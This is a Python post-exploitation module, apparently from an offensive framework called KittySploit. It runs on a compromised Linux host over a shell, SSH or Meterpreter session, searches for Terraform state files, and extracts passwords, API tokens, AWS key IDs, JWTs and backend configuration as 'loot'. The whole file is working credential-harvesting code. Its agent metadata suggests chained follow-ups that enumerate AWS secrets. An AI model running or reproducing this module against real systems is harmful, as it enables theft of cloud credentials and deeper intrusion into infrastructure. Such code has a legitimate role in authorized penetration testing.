#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Scan local Terraform state files for sensitive values and backend hints."""

from __future__ import annotations

import json
import re
from typing import Any, Dict, List

from kittysploit import *
from lib.post.linux.session import LinuxSessionMixin
from lib.post.linux.system import System

_SECRET_PATTERNS = (
    (re.compile(r"(?i)(password|secret|api_key|token|private_key)\s*[:=]\s*['\"]?([^\s'\"#,}{]{8,})"), "keyword"),
    (re.compile(r"AKIA[0-9A-Z]{16}"), "aws_key_id"),
    (re.compile(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+"), "jwt"),
)


class Module(Post, System, LinuxSessionMixin):
    __info__ = {
        "name": "Terraform State Secret Hunt",
        "description": (
            "Locate terraform.tfstate / *.tfstate backups on the host and extract "
            "backend blocks plus likely secret material (authorized assessment)."
        ),
        "platform": Platform.LINUX,
        "author": "KittySploit Team",
        "session_type": [SessionType.SHELL, SessionType.SSH, SessionType.METERPRETER],
        "tags": ["terraform", "iac", "secrets", "loot"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "chain": {"suggested_followups": ["post/hashicorp/gather/policy_audit", "post/aws/gather/enum_secrets"]},
        },
    }

    search_roots = OptString("/var /home /opt", "Space-separated roots to search", False)
    max_files = OptInteger(12, "Maximum state files to parse", False)
    state_path = OptString("", "Single state file path (skips search when set)", False)
    export_json = OptString("", "Optional JSON export", False)

    def _sh(self, cmd: str) -> str:
        try:
            return (self.linux_execute(cmd) or "").strip()
        except Exception:
            return ""

    def _find_states(self) -> List[str]:
        single = str(self.state_path or "").strip()
        if single:
            return [single] if self._sh(f"test -f {single} && echo yes") == "yes" else []
        roots = str(self.search_roots or "/var /home /opt").split()
        found: List[str] = []
        for root in roots:
            listing = self._sh(
                f"find {root} -maxdepth 6 -type f \\( -name 'terraform.tfstate' -o -name '*.tfstate' -o -name '*.tfstate.backup' \\) "
                f"2>/dev/null | head -n {int(self.max_files or 12)}"
            )
            found.extend([line.strip() for line in listing.splitlines() if line.strip()])
        return list(dict.fromkeys(found))[: int(self.max_files or 12)]

    def _scan_text(self, text: str) -> List[Dict[str, str]]:
        hits: List[Dict[str, str]] = []
        for pattern, kind in _SECRET_PATTERNS:
            for match in pattern.finditer(text):
                val = match.group(2) if match.lastindex and match.lastindex >= 2 else match.group(0)
                hits.append({"kind": kind, "sample": val[:80]})
                if len(hits) >= 40:
                    return hits
        return hits

    def run(self):
        print_info("=" * 80)
        print_status("Terraform state secret hunt")

        paths = self._find_states()
        if not paths:
            print_warning("No Terraform state files found")
            return self.module_result(success=True, data={"files": []})

        results: List[Dict[str, Any]] = []
        for path in paths:
            body = self._sh(f"head -c 500000 {path} 2>/dev/null")
            backend = ""
            if body:
                m = re.search(r'"backend"\s*:\s*\{[^}]{0,400}\}', body)
                backend = m.group(0)[:400] if m else ""
            hits = self._scan_text(body or "")
            results.append({"path": path, "backend_snippet": backend, "hits": hits})
            print_info(f"  {path}: {len(hits)} pattern hit(s)")

        if self.export_json:
            path = str(self.export_json).lstrip("/")
            if self.write_out_dir(path, json.dumps(results, indent=2), quiet=True):
                print_success(f"Exported to {self.output_dir_path(path)}")

        print_success(f"Scanned {len(results)} state file(s)")
        return self.module_result(success=True, data={"files": results})